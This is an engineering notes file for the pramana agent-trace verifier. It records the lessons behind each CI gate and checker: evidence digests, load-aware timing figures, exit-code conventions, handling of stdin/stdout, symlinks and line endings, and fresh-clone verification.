# Rules the gates taught us

Each line here is a gate that failed on real work in this repository. They are written where the
lane reads them, not where the author hoped someone would find them.

## Run a checker against what will actually be committed

A checker that reads the working tree and a checker that reads the commit are different
instruments, and only one of them answers "will this commit pass".

Measured twice, in two repositories, on the same day (2026-12-30):

- **pramana.** `scripts/check_readme_row_numbers.py` reads `README.md` out of a git ref, not the
  working tree. A hand-written row was reported clean when the checker was run directly and came
  back STALE the moment precommit passed it the index. Two cycles were spent on a README that was
  never going to be accepted.
- **loghawk.** The same shape: a guard that resolved the file it was given at `origin/main` while
  precommit handed it the index, so a regenerated number was checked against the previous push.

The rule: when a check has a `--ref` (or reads a file a build regenerates), run it against the
commit or index that is about to land. `git add -A` first, then the checker, then the commit. A
green run against the working tree says nothing about the commit.

## A number in a sentence belongs to the generator that makes it

A figure the generator writes stays true; a figure a person types beside it does not, and the
guard covers the copy that cannot go stale while missing the one that can.

Measured twice in this repository on 2026-12-30:

- **The digest's share of a run.** The measured table said "about a third of a run at this
  size". That was true at `2c5b662` and false one commit later, when `9f15429` made the digest
  twice as cheap: `render_figures.py` regenerated the number beside the sentence and left the
  sentence alone, because the sentence was prose it did not own. It was published for about half
  an hour. `measure.py` now records `report_build.share_percent` and the row states that.
- **The freshness window.** The same number typed in two places - the page and the guard - so a
  change to one left the other claiming a window that no longer applied.

The rule: if a sentence carries a number, either the generator writes the sentence or the
sentence carries no number. A ratio typed by hand is a claim; a ratio computed where the numbers
are is a figure.

## An estimator and its sample size travel together

Two minima are comparable only when the samples are the same size. A smaller sample is biased
upward, because it has fewer chances at a fast run.

Measured here on 2026-12-30: the published figure is the best of 21 timed runs, and the gate
that holds it was taking the best of 5. On a quiet box - load average 0.07 - the gate measured
34.7 ms against a recorded 31.0 ms, a 12% gap that was sampling, not a regression. At nine runs
the two sides agreed: 178.6 ms against a recorded 178.2 at 100,000 events, band unchanged.

The rule: a figure quoted without its N is not comparable to one quoted with it, and a check
that compares a statistic must take the same statistic over a sample of the same size.

## A commit cannot ride on a red gate

Running the gate and the commit in one shell call means the commit does not depend on the gate's
result; it merely shares a command line with it. Two commits in one session landed with
`check_all` red for exactly that reason.

`check_all.py` now writes `.git/pramana-gates.json` with a fingerprint of the tree it passed -
HEAD, the porcelain status, and the diff against HEAD - and `commit.py` refuses a tree without a
matching mark. A tree edited after the gate is a different fingerprint, and a commit in the same
call as its gate finds no mark yet.

## A probe does not edit the working tree

Probing the gate marker needed a tree that differed from the mark, and the cheapest way to make
one was to append a line to `measure.py` - which was carrying an uncommitted change at the time.
`git checkout -- measure.py` then discarded the change the probe was never about.

The rule: a probe builds its own state. Either it runs in a temporary repository (the marker's
five tests do), or it uses a flag that exercises the check and stops - `commit.py --dry-run` runs
the identity, staging, marker and precommit checks and commits nothing, so the refusal can be
seen without touching a tracked file. Never point a probe at a path that holds live work.

## A recording is valid at the load it was taken at

The same tree measured 31 ms for 20,000 events on a quiet afternoon and 35-45 ms while this
lane was measuring it, with the load average between 0.03 and 0.45 on one core. That is why the
load average is recorded beside the figure and why the timing gate now declines to measure above
a per-core ceiling: on a busy box the number describes the box, and a gate that samples fewer
runs to reach green measures least where the number is least trustworthy.

A decline is exit 75 (`EX_TEMPFAIL`): `check_all` prints it as `skipped`, not `pass` and not
`FAIL`. Waiting, or `--any-load` for a recording deliberately taken under load, are the two ways
forward.

The writer holds the same line as the reader. `measure.py` recorded 244.5 ms for 100,000 events at
a load average of 0.43 and put it on the page, because only the gate that reads a recording had a
ceiling and the script that writes one did not. It now samples the ambient load before adding its
own work to it and refuses with the gate's own sentence, so the refusal arrives before the number
does. The same run on a quiet box read 169.7 ms.

The limit this leaves: the published figure is an absolute number that only holds on this box at
a comparable load. The machine-independent comparison - old code against new code, timed in the
same session - is the form that survives a drifting box, and it is what to reach for when a
recording and a fresh timing disagree. It was used on 2026-12-30 to prove that a re-recorded
spread was the machine's drift rather than a regression: `e40e7c2`, whose own recording says
31.1 ms, read 35.5 ms on the same box hours later, and failed its own gate.

## The quick start is run on a fresh clone, by a test

Every tool has a quick start, it is the first thing anyone runs, and it was written on the
author's box where every path in it existed. `pramana`'s first command was
`verify policy.json trace.jsonl`, and a fresh clone holds neither file: the first line a stranger
ran printed `error: policy not found: policy.json`, which reads as a broken tool rather than as
stale instructions, and a stranger cannot tell the difference.

The rule: a test parses the quick-start block out of the README and runs every line on a temporary
copy of the repository, skipping only the clone and the suite. A line that exits 2 - the "your
input is wrong" code - fails the test, because for a documented command that means the
documentation is wrong. The exit codes the block's own comments claim are asserted too, so a
command that silently starts passing is caught as well as one that starts failing.

## A record the tool cannot read is not an empty event

An empty event is a statement about the trace: there was a record here and it said nothing. A
record in a schema the tool does not know is a different statement, and printing the first when
the second is true turns a refusal into a pass.

Found by handing `verify` a file of records from a schema it does not read:

```
{"x": 1}
{"y": 2}
```

Both lines parsed, both became message events with every field empty, and the run printed
`verdict: within-policy  violations 0  evidence 2 events in 1 file(s)` with exit 0. The evidence
had not been read at all, and the tool said it was clean. `ingest` described the same file as
`was read as openai and held no tool calls`, which reads as an empty export rather than as a file
nothing could read.

The rule: a record that names none of the fields the reader uses (`type`, `role`, `tool`, `text`,
`args`, `result`, `url`, `path`, `domain`, `source`, and the aliases `normalise()` falls back to)
is a line that could not be read. It goes in the same list as a line that would not parse, so the
verdict word becomes `partial evidence`, the sentence names the line, and the exit code is 1 -
because a tool call in a schema this build does not know could be sitting in the record that was
skipped, and `--allow-parse-errors` is the deliberate way past that. A record naming a recognised
foreign format is told which format it is, since the reader can say that much: an OpenTelemetry
document is read by `pramana ingest`, not by `verify`.

The limit this leaves: the field list is the whole of what the reader understands, so a trace in
an unfamiliar schema is refused rather than half-read. That is the intended direction - a refusal
a stranger can act on beats a green verdict over nothing - and `ingest` is where a new schema gets
a reader.

## A line number belongs to the evidence that produced the report

A finding is exported to a code scanner as a file and a line. Both are computed when the log is
written, from a path the caller supplies, so a path that merely exists is not enough: the number
is only true of the evidence the report was built from.

Two ways it was untrue, both found by exporting the same report twice:

- A record the reader skipped still counted in the line map, so every event after it pointed one
  line early. A trace of three lines, the first naming nothing this tool reads and the third a
  denied `shell` call, exported a finding at line 2. It is line 3.
- `--evidence` accepted any path that existed. Handed a different file, the export wrote a log
  with every finding and no location, exited 0, and printed `"with_location": 0` as if that were
  an answer. Handed a longer file, it would have pointed at whatever line sat at that index.

The rule: the report carries the digest of the evidence it read, so the export compares it with
the digest of the evidence it was given and refuses on a mismatch, naming both digests and the
consequence - every line number would point into a different file. The comparison renumbers the
files in the order they produced events, because that number is a position in the list of files
read and not something the trace said: a report written while the directory still held the report
itself must not stop matching its own evidence.

The limit this leaves: the digest is over the events, so evidence edited to keep every event and
add an unreadable line still matches. That is the same limit the report hash has, and the
reader's own error list is what says the line was there.

## A figure carries the condition it was measured under

A timing is a fact about a box as well as about the code, and the page printed one without the
other. The recording now stores the load it was taken at, `measure.py` refuses to write one taken
above the ceiling, the gate that reads a recording refuses one whose own stored load is above it,
and the page prints the load average and core count in the same sentence as the figure.

Two readers were misled by the same missing sentence: the visitor, who saw 244.5 ms for 100,000
events and could not know the same code reads 169.7 ms on a quiet box, and the next person to
re-record it, who had no baseline condition to compare against. The rule is the one the
measurement section already states, applied to the surface people read: a number whose meaning
depends on a condition travels with that condition or it is not a number.

## A number is spelled the same way on the page as in the files it comes from

`toLocaleString()` with no locale takes the visitor's. On an en-IN browser the measured table read
`1,00,000 events` and `6,04,230 events/s` while README.md and FACTS.md, written by Python's
`format(n, ",")` from the same recording, read `100,000` and `604,230`. The page's whole claim is
that its figures come from the files beside it; a visitor reading a lakh-grouped number next to a
Western-grouped one is being asked to notice a difference the page cannot explain.

The rule: the page formats numbers with a fixed locale, in one helper, and a test refuses a second
locale-aware call site. Found on the live page after the load condition landed, which is where the
grouping was first visible because the sentence beside it now carries two more numbers.

The ceiling is on the ambient load, not on the peak. The peak is sampled while `measure.py`'s own
bursts are running, so on one core it read 0.34 on a box that was at 0.13 before the run started:
the first version of this gate refused a recording taken on a quiet machine. A ceiling on the peak
measures the measurement.

## A spelling is not a fact about the evidence

`.jsonl` and `.JSONL` are the same extension. A directory holding `TRACE.JSONL` was refused with
"holds no .json or .jsonl file, so no evidence was read", which is the tool declining to read a
trace it can read: a tool that upper-cases its export names, or a name typed in capitals on a
case-insensitive filesystem, was enough. The extension test now compares lower-cased names, in one
helper used by the directory walk, the session reader and the note that explains an empty one.

Same family as CRLF against LF, a backslash path separator, and a thousands separator: the code
was reading how a platform spells a thing instead of what the thing is.

Two names that differ only in case, in one directory, are refused rather than resolved. On a
case-insensitive filesystem they cannot both exist, so a directory holding both was assembled
where the names are distinct; reading both counts one trace twice, and reading one is a choice the
filesystem's listing made. The sentence names both. The directory is part of the comparison, so
`a/t.jsonl` and `b/t.jsonl` are two files in two places and nothing is refused.

## A clause that matches nothing has to say so

`declared.paths.write_allow: ["/tmp/work/"]` warned that the entry "matches only the directory's
own path", which reads as a narrow but real declaration. Evidence paths are compared without a
trailing separator, so the entry matched nothing at all: every write under `/tmp/work` was flagged
outside the declared paths, and the author had been told their clause covered a directory.

The warning now says it matches nothing, and names both correct spellings. The same pass made the
opposite boundary explicit: a write that names a declared root exactly is flagged, correctly, and
the finding says why - `/tmp/work/**` covers the files under that root, not the root itself.

## A verifier that is quiet proves nothing unless the same generator can make it speak

The false-positive figure rested on eight hand-written normal traces, a denominator a reader has to
take on trust. `measure.py` now generates a hundred short traces of ordinary work that respect the
shipped policy, and one trace per check per seed with exactly one clause broken, and publishes both
counts: `0 of 100` ordinary traces flagged, `99 of 99` planted violations caught over nine checks.

Building it found a plant that planted nothing: an unapproved write added to a trace that already
carried an approval for that agent is not an unapproved write, because an approval covers later
calls by the same agent. The trace was clean and the "miss" was in the fixture, not the verifier -
which is the failure mode of a generated corpus, so the test asserts the caught count as well as
the clean one.

## The stamp commit carries only the stamp

`stamp_build.py` commits the sha it names into `build.json` and `index.html`. A commit before it
was refused by the gate marker, the working tree still held a whole feature, and the stamp
committed everything under a message that said "Stamp build <previous head>" - a commit whose
message misdescribes its content, which is the same fault as a page that misdescribes its number.

The script now reads `git status --porcelain` and refuses unless every changed path is one of the
two stamp files, naming the others. A rename is judged by its new path, since that is the file the
commit would carry.

## A second read of the evidence is a second parse

An export of a directory parsed the evidence three times: once for the digest the report is checked
against, once to build the line map, and once more for the line numbers themselves. The reader now
records the physical line on each event (`_line`, left out of the digest because it is a fact about
the file's layout and not about what the evidence said), so the map is a lookup over events the
export already holds.

Measured on a 100,005-event trace with five findings, three runs each, interleaved in one session:
2678.4 ms before, 1846.3 ms after, 31% faster, with the same five lines in the log.

The change also found a case the old path never had to think about: a one-line JSONL file is read as
one JSON document, not line by line, so the document branch had to record line 1 or its findings
exported with no location at all.

## A zero over a hundred is not a rate

"0 of 100 generated ordinary traces flagged" cannot tell a verifier that never fires from one that
fires once in two hundred. The generated corpus is ten thousand traces now, with the hundred
reported beside it: the seeds run from zero, so the hundred is the first hundred of the ten
thousand and the two figures are a prefix of one another rather than two samples.

Zero in a hundred thousand bounds the rate at about 0.003% at 95% confidence (the rule of three:
with no events in n trials the upper bound is about 3/n). That bound is over this generator's traces
and not over the world, and the row says so. The sweep takes about 14 s, recorded beside the figure.

At ten thousand the sweep was clean; at a hundred thousand it flagged one trace, seed 80306: five
identical `summarise` calls by one agent against a declared `max_repeats` of four. The verifier was
right and the generator was wrong - it capped the tool mix and the outbound count but not identical
repeats - so the generator now respects that limit too, and a test holds it over three thousand
seeds. That is what a larger corpus buys: a one-in-a-hundred-thousand case in the fixture, found
before it was published as a zero.

## A check the policy cannot reach is not a check that passed

Ten checks and a clean verdict reads as ten satisfied checks. A policy that declares no network
clause leaves PRM-005 with nothing to compare against, and one that declares no limits leaves three
more: they cannot fire however the agent behaves, and `--coverage` said only that they raised no
finding - which a reader takes as satisfied.

`verify --coverage` now adds a block naming every check the policy leaves unreachable, with the
clause that is missing, and a test holds the shipped policy to leaving none. It is the same fault
as a clause that can never match, read from the other side: there the policy looked protective, here
the verdict looked complete.

The text output and the JSON block have to carry the same facts. The text named the unreachable
checks and `coverage.without_finding` did not, so a pipeline reading JSON could not tell a satisfied
check from one that could not fire - the same gap, still open on the machine-readable path. Both
carry `unreachable` now, with the missing clause for each, and a test asserts the two agree and that
asking for coverage does not move the hash.

Lint is where a policy is read, so the policy's own coverage belongs there. An author had to run a
verification and ask for `--coverage` to learn that a clause they never wrote leaves a check with
nothing to do; `lint` now names them, in the text output and in the JSON block, and exits 0 - an
undeclared clause is a limit of the policy, not a clause the verifier cannot use, and conflating the
two would make lint refuse every policy that does not declare everything.

`derive` writes what the trace shows, so its starting policy leaves several checks unreachable, and
the author is the person most likely to read that file as finished. It names the missing clauses
now, in the same breath as the sentence that already said the policy describes rather than approves.
The test asserts the printed list and the file agree, because a sentence that names different gaps
from the file it just wrote is its own kind of wrong.

## The artifact a command writes is the evidence the next command reads

The converters hand back raw records, so `ingest` wrote them raw: an OpenTelemetry or
chat-completions export ingested to a file and read back produced different arguments from the
directory it came from, because `args` was an object in the file and a flattened string when the
directory was read. The same evidence therefore had two report hashes depending on the route a team
took to it - verify the directory, or ingest it and verify the output.

`ingest` normalises each event before it writes it now, and a test asserts the two routes agree on
every field the digest covers.

Dropping `file` from the digest was the rest of it, and it landed in 1.8.0 with every published hash
regenerated from the script that measures them. After the normalisation, `file` was the only field
that differed between the two routes, and it was a filing fact in a hash that is supposed to cover
what the evidence said. Both routes now produce one `evidence.sha256`; the report hash still differs,
because the report records how many files were read, which is true of the run.

## An ingest written inside the folder it read

`ingest evidence/ --out evidence/all.jsonl` is the obvious thing to type, and it leaves the folder
holding every event twice: `verify` on that folder then counts each one twice and reports findings
the agent never made twice over. Nothing in the report can tell a duplicate from a real repeated
call - the two differ only in their position in the evidence - so no report-side check can catch it.
The warning is printed by the command that creates the duplication, naming the folder and the two
ways out: verify the ingested file itself, or write it outside the folder.

Found by running the tool the way a stranger would: ingest a trace, put the output next to it, then
verify the folder the way the README's own example invites.

## The stylesheet key names this build too

`style.css?v=1.7.7-b5df9a5c` sat in the page's `<head>` while the page was build 1.8.0 with a
verifier key of `1.8.0-42af2b8`. The stamp wrote the script key and the meta tag and had never been
taught about the stylesheet, so the one asset key nobody read drifted two releases behind: a
returning visitor could be served a cached stylesheet under a key naming an old build, and nothing
about the page would look wrong. The stamp writes all three keys now, and the guard that compares
the page to `pramana.py` and `build.json` reads the stylesheet's key as well.

Found by grepping the site for version strings after a release, which is the pass that catches a
number in prose that no gate holds.

## One file listed twice is one piece of evidence

A directory holding a symlink to a trace, or a hard link to it, read that trace twice: the same
bytes counted as two events, so one denied call reported as two violations and a clean run as a
busier one. Nothing in the report could tell that apart from an agent that really did call the tool
twice.

Identity is the device and inode a name resolves to, which covers a symlink and a hard link alike -
`realpath` would catch only the first, and a hard link is the same file by every measure that
matters. The duplicate is named on stderr and read once; two separate files that happen to hold the
same text are still two pieces of evidence, because a copy is not a link.

Found by putting a symlink loop in an evidence folder and noticing the verdict said two events.

## A named pipe is not evidence

A `mkfifo trace.jsonl` in an evidence folder made `verify` wait for a writer that was never going to
come: no output, no error, no exit. Killed at eight seconds it had printed nothing. A tool that hangs
is worse than one that refuses, because a pipeline waits on it forever and nothing tells the reader
anything is wrong.

Only regular files are read now, and the one that was skipped is named on stderr - a socket or a
device node is the same hazard, so the test is "is this a regular file", not "is this a pipe". The
report for the rest of the folder is unchanged: the same events, the same hash.

Found by putting a FIFO in a folder to see whether the walk would try to read it.

## Glob matching is cached per pattern, not per pattern-and-path

`glob_match` looked up a cache keyed on (pattern, value). With 100,000 distinct paths against a
two-pattern deny list that is a 100,000-entry working set through an 8,192-entry cache, and the
leading-`**/` forms were recomputed on every miss. The forms a pattern needs are a property of the
pattern alone, so they are compiled once per pattern now and the pair cache is gone.

Measured in one process, same data, caches cleared before each run: **997.2 ms -> 642.0 ms (35.6%
faster)** on a 100,000-event trace with 49,956 violations, and **250.9 ms -> 227.4 ms (9.4% faster)**
on the standard generated 100,000-event corpus. Both runs produce the identical violation count, so
this is speed with the verdict unchanged.

## The hero sheet describes the sample report

The hero's static markup carried `93a09a7e…` while `results/sample-report.json` had moved to
`b91ebc9e…`. The page paints the hero from that file as soon as the script loads, so the stale value
was invisible to anyone with JavaScript - and it was the first number a reader saw, and all of one a
reader without the script would ever see.

`scripts/check_hero_sheet.py` compares every static field in the hero - policy name, verdict word,
violation count, evidence row, agent row, event row and the hash - against the sample report, and
fails naming the field. Found by grepping the page for hashes after a release, the same pass that
found the stylesheet key.

## Every hash in the page comes from the record

The stylesheet key, the footer version and the hero's sha256 were three stale numbers found in one
night, each a value the script overwrites at load: invisible to anyone with JavaScript, and the first
thing a reader sees without it. Each was found by grepping the page after a release, which is a habit
and not a gate.

`scripts/check_page_hashes.py` is the gate for the hash class: a hex string of twelve characters or
more in `index.html` has to appear in `results/*.json` or `build.json`, or be listed in
`docs/page-hashes.json` with the reason it is there. Twelve is short enough to catch a truncated hash
and long enough to leave CSS colours and the seven-character build in an asset key alone. Proved to
bite: with the hero's old hash restored in a copy of the tree it exits 1 and names the token.

## `-` is stdout for `--report` too

`--report -` wrote a file literally named `-` into the working directory and printed the verdict
text to stdout. `-` means stdout for `ingest --out -` and for evidence read from stdin; it was a file
name for `--report`, which is the same fault fixed in the sibling flag and left standing here.

The report now goes to stdout and the verdict text to stderr, so the stream carries one document:
`verify ... --report - | diff /dev/stdin report.json` reads the report and nothing else. A test
asserts the bytes are identical to what a named file would hold, so the two routes cannot drift.

Found by trying the convention on the one flag that had not been taught it.

## `-` is a stream, never a name

Three faults of one kind in this tool's history: `ingest --out -` wrote a file called `-`,
`verify --report -` did the same, and `policy-diff --evidence -` raised a `FileNotFoundError`
traceback about a file called `-` instead of reading the pipeline it had been handed.

The convention now lives in one function, `load_evidence_arg`, which every command that reads
evidence calls, so a command added later cannot get it wrong on its own. A test runs `verify`,
`ingest` and `export` with `-` in a temporary working directory and asserts that none of them
writes a file by that name and none of them prints a traceback - the rule behind the three faults
rather than three fixes.

Found by trying the convention on each flag in turn instead of assuming the siblings agreed.

## The fourth `-`: `export --out -`

`export --format sarif --out - policy.json report.json` wrote a SARIF document into a file called
`-` and printed only the summary. That is the fourth instance of the convention being missing from a
flag, and it survived the test written to catch exactly this because that test invoked the command
with `--policy`/`--evidence` - options the parser does not have - got a usage error, and asserted
happily on a command that never ran. A check that cannot see what it is checking is not a pass.

`--out -` now writes the document to stdout and the summary to stderr, like `ingest --out -`. The
test passes the positionals the parser actually takes and asserts the return code is 0, the stream
carries a JSON document, and no file named `-` exists - so the next flag that forgets the
convention fails on the document rather than on the absence of a file.

## `ingest -` reads stdin

`cat export.json | pramana.py ingest - --out trace.jsonl` said "input not found: -", naming a file
nobody meant to exist. `-` is stdin for `verify` and for `policy-diff`, and `ingest` is the command a
stranger uses to convert an export, so it is the one where piping matters most.

The text goes through the same converters a file does and the label is the only difference: ingesting
`examples/otel-agent-run.json` from stdin and from disk produces the same six events and the same
evidence digest, which a test asserts. The summary goes to stderr so the stream carries the evidence.

## How a probe lies, and how this repository's guards are kept honest

Five rules that came out of a night of finding faults, each with the instance here that made it real.

**A declaration is a claim.** A note that says "not measured because the box was busy" or "no case
because the environment cannot do it" has to name something that exists. The load gate refuses at
load above 0.30 and says so; the figures are then recorded from a quieter run rather than the gate
being bypassed with `--any-load`. A false exemption reads as honest and protects nothing.

**A crash is not a verdict.** Every guard here exits non-zero on an exception, and `check_all`
counts anything that is not 0 or 75 as a failure, so a guard that raises fails loudly rather than
passing as a rejection. `check_page_hashes`, `check_hero_sheet` and `check_asset_version` each print
the field and the value before returning 1.

**Never read `$?` after a pipe.** `cmd 2>&1 | tail` gives the status of `tail`. Two findings in one
night were read wrong this way and one of them was nearly reported as a defect; the exit code is
now taken from the command itself, before any pipe.

**A mutation must land inside the subject.** The gate tests here rewrite a copy of the tree and
assert the refusal, because a mutation that lands somewhere the guard does not read proves nothing
about the guard. When a guard still passes after a mutation, the guard is usually right.

**A comment that states a number rots.** Every measured number in a comment now carries the date it
was measured, because a comment is a fixture nobody told it was one.

## A fresh clone is not necessarily a complete one

The only job in the workflow that reads history - the README figures checked against `origin/main` -
sets `fetch-depth: 0`. The others take the default, which is a single commit, and that is fine here
because nothing else in the repository looks further back than `HEAD`: `commit.py` reads the commit
it just made, `stamp_build.py` reads `HEAD`, and the identity test compares `rev-parse HEAD` before
and after a refused commit.

The check to make before trusting a verification is therefore one command, and it costs nothing:

    git rev-parse --is-shallow-repository

Checked 2026-12-31: the working clone is full (367 commits, back to the first), and so is the
throwaway clone used for the stranger test (364, three behind at the time). A guard that reads
history in a shallow clone silently narrows what it can see, so if one is ever added, it has to ask
this question before it reports an object missing.

## A guard verified where it was written has not been verified

Three guards in this fleet passed in the state they were written and failed where they were read: a
test that asserted the writer's behaviour, two guards run in write mode while their check mode was
red, and a record compared with a value computed at run time - equal before the commit landed and
different at the new HEAD.

So every guard here is re-run at the new HEAD in a fresh clone, which is the only reader that
matters:

    git clone https://github.com/Samrudh2006/pramana.git /tmp/freshhead
    cd /tmp/freshhead && python3 -m unittest discover -s tests && python3 scripts/check_all.py

The CI `claims` job is exactly that reader, and it fetches full history so the stamp comparison runs
there. Checked 2026-12-31 at `467ce43`: `check_asset_version`, `check_hero_sheet`,
`check_page_hashes`, `check_example_hashes` and `stamp_build.py --check` all exit 0 in a fresh
clone, the suite runs 320 tests, and `check_all` returns "every gate returned 0".

A guard with two modes is only verified in the mode a reader runs: `--write` passing says nothing
about `--check`, and `stamp_build.py --check` is run in that fresh clone for that reason.

## Commit identity has three answers, not two

`check_commit_identity.py` exited 1 for "no identity configured in a clone where nothing is staged",
which a reader downstream takes as "the code is wrong" about a tree where nobody was going to commit.
A fresh clone is exactly that tree.

Now: **0** when every answer is the owner's; **1** when a commit would carry someone else's identity
or HEAD already does; **3** when this clone cannot say - no repository-local identity and nothing
staged, or a shallow clone whose history cannot be read.

The wording matters as much as the code. A fresh clone here is **not** unconfigured: it inherits
`Instinct Agent <agent@instinct.com>` from the global config, so the honest sentence is "a commit
made here would be authored by 'Instinct Agent <agent@instinct.com>', inherited from the global
config". A refusal that misdescribes the state is the same fault one layer up, and it was fixed
after being measured in a clone.

The same global config sets `core.hooksPath = /dev/null`, so no hook runs anywhere: the enforcement
lives in the landing path (`commit.py` sets the four identity variables in the environment of the
commit itself), not in `.git/hooks`. `check_all` prints 3 as skipped, like 75, and neither is a failure of the repository.

Proved in fresh clones at `--repo`, one branch each: no identity and nothing staged -> 3, shallow
clone with the owner's identity -> 3, wrong identity on a staged commit -> 1. No count is printed in
any of them: a formatted number that can be zero or missing is a number nobody can act on.

## Every pinned commit still exists

A history rewrite erases commits, and every file that pinned one starts lying: a figure file naming
the commit it was measured at, a page naming its build, a test naming an object it expects. A sibling
lane's rewrite removed a commit another repository's figures pinned, and three of that repository's
jobs went red while nothing was wrong with its pages.

`scripts/check_pinned_commits.py` enumerates every forty-character hex string in a tracked text file
and asks git for it. Sixty-four-character digests are sha256s of evidence and are not looked at; a pin
that is deliberately not an object here is listed in `docs/pinned-commits.json` with the reason.
Checked 2026-12-31: three pinned shas, all of them objects in this repository.

The rule for a rewrite, if one is ever authorised here: search every file for the erased shas, move
each pin to the rewritten commit, re-read the numbers at the new commit rather than assuming they are
unchanged, and tell any lane whose figures pin this repository's commits.

## A literal list is a list of the cases you thought of

The README-row guard decided "git could not read this object" by matching two strings: "inflate: data
stream error" and "unable to unpack". That is a list of the corruption messages one author had seen. A
corrupt object reports itself in as many ways as there are ways to corrupt one - "unknown compression
method", "loose object ... is corrupt", a short pack - and every message that was not on the list was
read as "the file is not in that ref", which is the wrong fact and the one that sends a reader looking
for a missing file.

The benign case is named instead: git says a path is not in a ref in a handful of phrasings
(`does not exist in`, `exists on disk, but not in`, `invalid object name`, `path '`, `ambiguous
argument`), and any other non-zero exit is git failing to read rather than the file being absent.

The same shape, found in a sibling repository the same night: a guard matching the single literal
"unverified:" missed a branch printing "skip repo: bad ref" and returning 0. Match the shape, not the
sentence you happened to write.

## A guard that examined nothing is not a pass

A sibling lane ported a guard whose phrase occurred nowhere in its repository: it examined zero
branches and would have read as coverage. The same shape arrived here with the new sweeps, so every
sweeping guard prints how many things it examined, and zero is "cannot decide" - exit 3, which
`check_all` prints as skipped - rather than a pass.

`check_page_hashes.py` with no hash in the page, `check_pinned_commits.py` with no pin, and
`check_readme_row_numbers.py` with no row carrying a source and a number all refuse to print success.
A guard with a floor of zero protects nothing, and a guard whose pattern happens to match nothing is
indistinguishable from a guard whose pattern is wrong.

## A difference over different evidence says so

`diff` already named a changed build and a changed policy, and stayed quiet when the **evidence**
changed. That is the one a reader comparing a run before a change with a run after most needs: a
violation that cleared may simply not be in the new trace, and "cleared" then reads as "fixed".

The report carries the evidence digest, so the comparison names it the way it names the build:

    warning: the reports are about different evidence: old hashed 169ead730624, new hashed c7ff323cd87b
             a violation that cleared here may simply not be in the new evidence

Two tests: different evidence is named, and the same trace twice is not.

## The suite's count is compared with the last commit

A count that can only be compared with a number somebody remembers is not a check. A sibling lane
overwrote a test file with `cat >` to a path that already existed in the repository: thirteen tests
disappeared, the suite ran, the count guard ran, and both agreed with the tree, because the tree was
self-consistent. What noticed was an arithmetic mismatch in a report - a person, twenty minutes
later, by accident.

`scripts/check_test_count.py` compares the count the tree records with the count at HEAD, which the
tree cannot edit, and demands a written reason for a drop: `docs/test-count.json` naming exactly the
`from` and `to` counts and why. A rise needs nothing. **0** no fall or an explained one, **1** a fall
with no reason or a reason that does not match the numbers, **3** nothing to compare against.

This repository's own history, checked when the guard landed: 380 -> 382 -> 385 -> 388 across the last
twelve commits, with the test file growing 5331 -> 5459 lines. Nothing was lost here; the guard is for
the day something is.

## A record no check reads is named

A trace of records whose `type` no check reads - `{"type": "mystery", "x": 1}` - verified as
within-policy, 0 violations, and said nothing about it. The verdict was honest, because nothing
looked; the report did not say that nothing could have.

The tool cannot refuse such a trace: a record type it does not model is not a parse error, and a real
export may carry record types pramana does not. So it says how many there are, in the same words the
empty-file note uses, on stderr - the verdict line and the report hash are unchanged:

    evidence note: 2 event(s) carry a type no check reads (mystery x2): they count in the evidence,
    and no check reaches them

A record that names a **tool** is not in this set: it is a tool call whatever its type says, so the
denied call under an unfamiliar word is reported rather than noted.

`--coverage` names them too, beside the checks that found nothing and the clauses the policy cannot
reach: those are the three ways a quiet report can mean nothing, and the coverage view is where a
reader goes to ask which one it was.

    events no check can reach: 2
      2 event(s) of type 'mystery': no check reads that type

## The live page is compared by content, not by its stamp

The live build stamp names the commit the page was **built from**. A commit that did not touch the
page does not need to move it, so comparing the stamp with HEAD reports a problem on every such
commit - five commits after a stamp can all leave the page identical, and calling that stale is a
false alarm every time.

`scripts/check_served_build.py` compares content: it fetches the served `index.html` and hashes it.
**0** identical, **1** the served page names a commit this repository does not have, **3** the deploy
is behind - where a screenshot now is a picture of the last build. Run it before attaching a rendered
result and put its answer beside the image. Measured here 2026-12-31: the live page and this
checkout's page hash the same (`ff32326d004d`).

## The page's report file is the command line's report file

The page offers the verdict as a file. The command line writes `json.dumps(report, indent=2,
sort_keys=True)` - keys sorted at every level, non-ASCII escaped - and the page was serialising the
same object with `JSON.stringify(report, null, 2)`. Same values, same `report_sha256`, different
bytes: a reader diffing the two saw a difference that was not there.

`reportText()` in app.js sorts keys at every level and escapes non-ASCII the way Python's json does,
and `scripts/check_report_text.py` runs that function in node against a report the command line just
produced, for an ASCII trace and one carrying a non-ASCII character. Measured: 886 bytes and 895
bytes, byte-identical in both cases. Without node the guard is 3, not a pass.

## The report is ordered by time when the evidence has time

The README states it - "with timestamps the report is ordered by time, so renaming an export must not
move the hash" - and nothing tested the half that is about order inside a file. The determinism
measurement covers renaming an export's files, not the same events arriving in a different sequence.

Both halves are facts worth pinning, and they are different facts. Measured here 2026-12-31: two
timestamped calls written in either order hash the same, and the same two calls without timestamps
hash differently - because then the order of the lines is the only order there is, and it is part of
what the evidence said.

## The checkout is byte-exact, and a guard keeps it so

The normalising helper is one defence and it can be forgotten by the next guard someone writes. The
other is to make the bytes the same everywhere: `.gitattributes` carries `* -text`, so a Windows
checkout does not rewrite LF to CRLF and every byte comparison in the repository is a content
comparison with nothing to normalise.

`scripts/check_checkout_bytes.py` keeps that true in both directions - the rule must still be there,
and no tracked text file may carry a CRLF - and it walks the tree when git cannot answer, because a
mutation harness copies a repository without its `.git` and a guard that reads `git ls-files` there
examines nothing and passes.

Measured here 2026-12-31: 76 tracked text files, none carrying a CRLF, `.gitattributes` pinning
`* -text`. Fired both ways: the rule changed to `* text` (named), and a CRLF appended to a text file
(named). A file with a NUL in its first 8 KB is not judged: normalising a binary is a false pass,
which is worse than the false red this prevents.

## A comparison between a tree and a commit is about content

A checkout on Windows holds CRLF where the blob in the commit holds LF. Any check that hashes a
working-tree file's raw bytes and compares them with a record taken from a commit therefore reads an
unchanged file as changed - and it is green on the machine it was written on. A sibling lane hit this
twice in one session: once in a build check, and again four hours later in a guard written after the
first fix.

`published.content_sha256` normalises line endings for text and leaves a file with a NUL in its first
8 KB alone, so a binary is never normalised into something a reader does not download. Both the record
`stamp_build.py` writes and the comparison `check_asset_version.py` makes go through it. Three tests
hold it: CRLF against LF is the same content, a real difference is still a difference, and a binary's
bytes are compared as they are. A fourth runs the guard over a fixture whose working tree is a Windows
checkout and asserts it reports nothing.

## The verifier record is checked against the commit it names

`build.json` records the sha256 of the `pramana.py` the page was built from, and the check compared
it with the working tree. That made the first change to `pramana.py` since the record was added
impossible to land: the record names the previous commit's bytes by construction, so the gate
demanded the stamp that can only follow the commit it was gating. Measured 2026-12-31, on that
change.

